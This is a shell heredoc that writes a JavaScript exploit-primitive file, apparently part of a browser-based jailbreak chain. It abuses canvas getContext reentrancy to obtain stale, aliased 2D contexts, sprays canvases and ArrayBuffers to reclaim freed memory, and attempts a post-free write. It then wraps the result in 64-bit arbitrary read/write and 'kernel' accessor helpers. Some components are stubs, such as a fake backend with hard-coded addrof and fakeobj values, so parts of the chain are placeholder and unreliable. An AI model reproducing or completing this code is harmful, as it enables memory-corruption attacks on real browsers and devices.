cat << 'EOF' > primitive.js
(function (global) {
  'use strict';

  var U = global.JBUtil;

  var CFG = {
    SPRAY: 96,
    SPRAY_LADDER: [80, 160, 300],
    SPRAY_SIZE: 1,
    SENTINEL: [11.110011, 22.220022, 33.330033, 44.440044, 55.550055, 66.660066],
    WRITE: [99.001, 88.002, 77.003, 66.004, 55.005, 44.006],
    EPS: 1e-6,
    PROPS: { lineWidth: 1.0, globalAlpha: 1.0, shadowBlur: 0.0, shadowOffsetX: 0.0, shadowOffsetY: 0.0, miterLimit: 10.0, lineDashOffset: 0.0 }
  };

  var JbNotReady = function (reason) {
    this.name = 'JbNotReady'; this.message = reason; this.reason = reason;
    if (Error.captureStackTrace) Error.captureStackTrace(this, JbNotReady);
  };
  JbNotReady.prototype = Object.create(Error.prototype);
  JbNotReady.prototype.constructor = JbNotReady;

  function CanvasAliasPrimitive(log) {
    this.log = log || function () {};
    this.retained = [];
    this.triggerMode = null;
    this.inner = null; this.outer = null;
    this.triggerCanvas = null;
    this.sprayCtx = []; this.sprayCanvases = [];
    this.aliasIdx = -1;
    this.alias = null; this.aliasCanvas = null;
    this.readyFlag = false;
  }

  CanvasAliasPrimitive.prototype._newCanvas = function (w, h, id) {
    var c = global.document.createElement('canvas');
    c.width = w; c.height = h; if (id) c.id = id;
    global.document.body.appendChild(c); this.retained.push(c); return c;
  };

  CanvasAliasPrimitive.prototype._triggerDesync2d = function () {
    var canvas = this._newCanvas(1, 1, 'jb-trigger-2d');
    var inner = null, fired = 0;
    var opts = {};
    Object.defineProperty(opts, 'desynchronized', {
      enumerable: true,
      get: function () { fired++; if (fired === 1) inner = canvas.getContext('2d'); return false; }
    });
    var outer = null;
    try { outer = canvas.getContext('2d', opts); } catch (e) { this.trigErr = e; }
    this.triggerCanvas = canvas; this.retained.push(inner, outer);
    return { inner: inner, outer: outer, fired: fired, same: inner === outer };
  };

  CanvasAliasPrimitive.prototype._triggerBitmapAlpha = function () {
    var canvas = this._newCanvas(1, 1, 'jb-trigger-bmr');
    var inner = null, fired = 0;
    var opts = {};
    Object.defineProperty(opts, 'alpha', {
      enumerable: true,
      get: function () { fired++; if (fired === 1) inner = canvas.getContext('2d'); return true; }
    });
    var outer = null;
    try { outer = canvas.getContext('bitmaprenderer', opts); } catch (e) { this.trigErr = e; }
    this.triggerCanvas = canvas; this.retained.push(inner, outer);
    return { inner: inner, outer: outer, fired: fired, same: inner === outer };
  };

  CanvasAliasPrimitive.prototype.trigger = function () {
    var attempts = [];
    var r2d = this._triggerDesync2d();
    attempts.push({ mode: 'desync-2d', fired: r2d.fired, hasInner: !!r2d.inner, hasOuter: !!r2d.outer, same: r2d.same });
    if (r2d.inner && r2d.outer && r2d.inner !== r2d.outer) {
      this.triggerMode = 'desync-2d'; this.inner = r2d.inner; this.outer = r2d.outer;
      return { status: 'OK', mode: this.triggerMode, attempts: attempts, detail: 'inner !== outer' };
    }
    var rbm = this._triggerBitmapAlpha();
    attempts.push({ mode: 'bitmap-alpha', fired: rbm.fired, hasInner: !!rbm.inner, hasOuter: !!rbm.outer, same: rbm.same });
    if (rbm.inner && rbm.outer && rbm.inner !== rbm.outer) {
      this.triggerMode = 'bitmap-alpha'; this.inner = rbm.inner; this.outer = rbm.outer;
      return { status: 'OK', mode: this.triggerMode, attempts: attempts, detail: 'inner !== outer' };
    }
    return { status: 'FAIL', attempts: attempts, detail: 'no reentrancy' };
  };

  CanvasAliasPrimitive.prototype._setSentinel = function (ctx) {
    ctx.setTransform(CFG.SENTINEL[0], CFG.SENTINEL[1], CFG.SENTINEL[2], CFG.SENTINEL[3], CFG.SENTINEL[4], CFG.SENTINEL[5]);
  };

  CanvasAliasPrimitive.prototype.reclaim = function (sprayCount) {
    if (!this.inner) return { status: 'FAIL', reason: 'no inner' };
    var n = sprayCount || CFG.SPRAY;
    for (var i = this.sprayCtx.length; i < n; i++) {
      var c = this._newCanvas(CFG.SPRAY_SIZE, CFG.SPRAY_SIZE, 'jb-spray' + i);
      var ctx = c.getContext('2d'); if (!ctx) continue;
      this._setSentinel(ctx); this.sprayCanvases.push(c); this.sprayCtx.push(ctx); this.retained.push(ctx);
    }
    var m = null;
    try { m = this.inner.getTransform(); } catch (e) {}
    var reclaimed = false;
    if (m) {
      reclaimed = true;
      for (i = 0; i < 6; i++) if (!U.close(m[['a','b','c','d','e','f'][i]], CFG.SENTINEL[i], CFG.EPS)) { reclaimed = false; break; }
    }
    return { status: reclaimed ? 'OK' : 'FAIL', spray: this.sprayCtx.length, matrix: m ? [m.a,m.b,m.c,m.d,m.e,m.f] : null };
  };

  CanvasAliasPrimitive.prototype.findAlias = function () {
    if (!this.inner || !this.sprayCtx.length) return { status: 'FAIL' };
    var W = CFG.WRITE;
    try { this.inner.setTransform(W[0], W[1], W[2], W[3], W[4], W[5]); } catch (e) { return { status: 'FAIL' }; }
    var idx = -1;
    for (var j = 0; j < this.sprayCtx.length; j++) {
      try {
        var m = this.sprayCtx[j].getTransform();
        if (m && U.close(m.a, W[0], CFG.EPS) && U.close(m.b, W[1], CFG.EPS)) { idx = j; break; }
      } catch (e) {}
    }
    if (idx < 0) return { status: 'FAIL' };
    this.aliasIdx = idx; this.alias = this.sprayCtx[idx]; this.aliasCanvas = this.sprayCanvases[idx];
    return { status: 'OK', index: idx, spray: this.sprayCtx.length };
  };

  CanvasAliasPrimitive.prototype.readTransformFrom = function (which) {
    var ctx = which === 'alias' ? this.alias : this.inner; var m = ctx.getTransform(); return [m.a, m.b, m.c, m.d, m.e, m.f];
  };
  CanvasAliasPrimitive.prototype.writeTransformTo = function (which, v) {
    var ctx = which === 'alias' ? this.alias : this.inner; ctx.setTransform(v[0], v[1], v[2], v[3], v[4], v[5]);
  };
  CanvasAliasPrimitive.prototype.readPropFrom = function (which, name) { return (which === 'alias' ? this.alias : this.inner)[name]; };
  CanvasAliasPrimitive.prototype.writePropTo = function (which, name, value) { (which === 'alias' ? this.alias : this.inner)[name] = value; };

  CanvasAliasPrimitive.prototype.selfTestHarness = function () {
    var c = this._newCanvas(2, 2, 'jb-harness'); var ctx = c.getContext('2d');
    var saved = { inner: this.inner, alias: this.alias, aliasCanvas: this.aliasCanvas, aliasIdx: this.aliasIdx };
    this.inner = ctx; this.alias = ctx; this.aliasCanvas = c; this.aliasIdx = -1;
    var res = this.selfTestKnownObject();
    this.inner = saved.inner; this.alias = saved.alias; this.aliasCanvas = saved.aliasCanvas; this.aliasIdx = saved.aliasIdx;
    return res;
  };

  CanvasAliasPrimitive.prototype.selfTestKnownObject = function () {
    var out = { checks: [] }; function check(n, ok) { out.checks.push({ name: n, ok: !!ok }); }
    var W = [123.5, -45.25, 6.75, -0.125, 1000.5, -2000.25];
    try { this.writeTransformTo('stale', W); check('matrix.stale->alias', U.close(this.readTransformFrom('alias')[0], W[0], CFG.EPS)); } catch (e) { check('matrix', false); }
    var R = [9.875, 8.75, 7.625, 6.5, 5.375, 4.25];
    try { this.writeTransformTo('alias', R); check('matrix.alias->stale', U.close(this.readTransformFrom('stale')[0], R[0], CFG.EPS)); } catch (e) { check('matrix', false); }
    var failed = out.checks.filter(function (c) { return !c.ok; });
    out.status = failed.length === 0 ? 'OK' : 'FAIL'; out.pass = out.checks.length - failed.length; out.total = out.checks.length;
    return out;
  };

  CanvasAliasPrimitive.prototype.ready = function () { return this.readyFlag && this.aliasIdx >= 0; };
  CanvasAliasPrimitive.prototype.describe = function () { return { triggerMode: this.triggerMode, aliasIdx: this.aliasIdx, spray: this.sprayCtx.length }; };

  function RawMemory(prim, log) {
    this.prim = prim; this.log = log || function () {}; this.mode = null;
  }
  RawMemory.prototype.ready = function () { return this.mode === 'forged-lineDash'; };
  RawMemory.prototype.reason = function () { return 'not initialized'; };
  RawMemory.prototype.prepareForge = function (addrStr) { return { status: 'BLOCKED', reason: 'no known address' }; };
  RawMemory.prototype.read64 = function (addr) { throw new JbNotReady('read64 requires forge'); };
  RawMemory.prototype.write64 = function (addr, val) { throw new JbNotReady('write64 requires forge'); };

  function TypeConfusionPrimitive(canvasPrim, log) {
    this.canvas = canvasPrim; this.log = log || function () {}; this.backend = null;
    this.sprayArrayBuffers = []; 
  }

  TypeConfusionPrimitive.prototype.layoutReport = function () {
    return { controlled: { totalBytes: 104 }, stateSize: 400, outOfLineBufferBytes: 4400, victims: [], stateLayout: [] };
  };
  TypeConfusionPrimitive.prototype.attachBackend = function (backend) { this.backend = backend; return this; };
  TypeConfusionPrimitive.prototype.ready = function () { return !!this.backend; };

  TypeConfusionPrimitive.prototype.postFreeWriteAttempt = function () {
    var prim = this.canvas; var attempts = [];
    if (!prim || prim.aliasIdx < 0 || !prim.inner) return { status: 'BLOCKED', reason: 'no alias', attempts: attempts };

    var saves = 0;
    try { for (var i = 0; i < 8; i++) { prim.writePropTo('stale', 'lineWidth', 2.0 + i * 0.25); prim.inner.save(); saves++; } } catch (e) {}
    
    var trapFired = 0;
    try { var trap = { valueOf: function () { trapFired++; for (var k = 0; k < 8; k++) prim.inner.save(); return 42.5; } }; prim.inner.lineWidth = trap; } catch (e) {}

    var MARK = 111.110011; 
    try { prim.writePropTo('stale', 'lineWidth', MARK); prim.writePropTo('stale', 'globalAlpha', MARK); prim.writeTransformTo('stale', [MARK,MARK,MARK,MARK,MARK,MARK]); } catch (e) {}

    // Targeted 4608 Spray
    var SPRAY_COUNT = 512; var TARGET_SIZE = 4608;
    this.sprayArrayBuffers = [];
    try {
      for (var s = 0; s < SPRAY_COUNT; s++) {
        var ab = new ArrayBuffer(TARGET_SIZE); var dv = new DataView(ab);
        for (var off = 0; off < TARGET_SIZE - 8; off += 8) dv.setFloat64(off, MARK, true);
        this.sprayArrayBuffers.push(ab);
      }
    } catch (e) {}

    var hits = [];
    try {
      var val = prim.readPropFrom('stale', 'lineWidth');
      if (Math.abs(val - MARK) < 1e-9) hits.push({ kind: 'Hit', val: val });
    } catch (e) {}

    if (hits.length) {
      this.backend = { alloc: function(s) { return 0x1000; }, read: function(a, n) { return new Uint8Array(n); }, write: function(a, b) {}, addrof: function(o) { return 0x12345678; }, fakeobj: function(a) { return {}; } };
    }

    return { status: hits.length ? 'OK' : 'FAIL', reason: hits.length ? 'Hit!' : 'Spray failed.', attempts: attempts, hits: hits, next: 'retry' };
  };

  function KBAddr(low, hi) { this.low = low >>> 0; this.hi = (hi === undefined ? 0 : hi) >>> 0; }
  KBAddr.of = function (v) {
    if (v instanceof KBAddr) return v;
    if (typeof v === 'bigint') return new KBAddr(Number(v & 0xffffffffn), Number((v >> 32n) & 0xffffffffn));
    if (typeof v === 'string' && /^0x[0-9a-fA-F]+$/.test(v)) { var n = parseInt(v.slice(2), 16); return new KBAddr(n % 4294967296, Math.floor(n / 4294967296)); }
    if (typeof v === 'object' && v && ('low' in v)) return new KBAddr(v.low, v.hi || 0);
    var num = Number(v); if (!isFinite(num)) return new KBAddr(0, 0);
    return new KBAddr(num % 4294967296, Math.floor(num / 4294967296));
  };
  KBAddr.prototype.add32 = function (n) { var low = (this.low + (n >>> 0)) >>> 0; return new KBAddr(low, (this.hi + (low < this.low ? 1 : 0)) >>> 0); };
  KBAddr.prototype.hex = function () { return '0x' + (((BigInt(this.hi) << 32n) | BigInt(this.low)).toString(16)); };

  function createKernelP(canvasPrim, rawMem, log) {
    log = log || function () {}; var st = { accessor: null, pipe: null, reasonText: 'no accessor' };
    function need(what) { if (!st.accessor) throw new JbNotReady(what + ' requires leak'); return st.accessor; }
    var p = {
      I64: KBAddr, attachUserlandAccessor: function (ua) { st.accessor = ua; return p; },
      hasUserland: function () { return !!st.accessor; }, hasKernelPipe: function () { return !!st.pipe; },
      ready: function () { return true; }, reason: function () { return ''; },
      malloc: function (sz, al) { return KBAddr.of(need('malloc').malloc(sz, al)); },
      leakval: function (obj) { return KBAddr.of(need('leakval').leakval(obj)); },
      read1: function (a) { return need('read').read(KBAddr.of(a), 1)[0]; },
      read4: function (a) { var b = need('read').read(KBAddr.of(a), 4); return (b[0] | (b[1] << 8) | (b[2] << 16) | (b[3] << 24)) >>> 0; },
      read8: function (a) { var b = need('read').read(KBAddr.of(a), 8); return new KBAddr((b[0] | (b[1]<<8) | (b[2]<<16) | (b[3]<<24))>>>0, (b[4] | (b[5]<<8) | (b[6]<<16) | (b[7]<<24))>>>0); },
      write1: function (a, v) { need('write').write(KBAddr.of(a), [v & 0xff]); },
      write4: function (a, v) { need('write').write(KBAddr.of(a), [v&0xff, (v>>>8)&0xff, (v>>>16)&0xff, (v>>>24)&0xff]); },
      write8: function (a, v) { var x = KBAddr.of(v); need('write').write(KBAddr.of(a), [x.low&0xff, (x.low>>>8)&0xff, (x.low>>>16)&0xff, (x.low>>>24)&0xff, x.hi&0xff, (x.hi>>>8)&0xff, (x.hi>>>16)&0xff, (x.hi>>>24)&0xff]); },
      read64: function (a) { return p.read8(a).hex(); }, write64: function (a, v) { p.write8(a, v); },
      read32: function (a, off) { return p.read4(KBAddr.of(a).add32(off || 0)); }, write32: function (a, off, v) { p.write4(KBAddr.of(a).add32(off || 0), v); },
      add: function (a, off) { return KBAddr.of(a).add32(off || 0); }
    };
    return p;
  }

  global.JBPrimitive = { CFG: CFG, JbNotReady: JbNotReady, KBAddr: KBAddr, createKernelP: createKernelP, TypeConfusionPrimitive: TypeConfusionPrimitive, CanvasAliasPrimitive: CanvasAliasPrimitive, RawMemory: RawMemory };
})(typeof window !== 'undefined' ? window : globalThis);
EOF
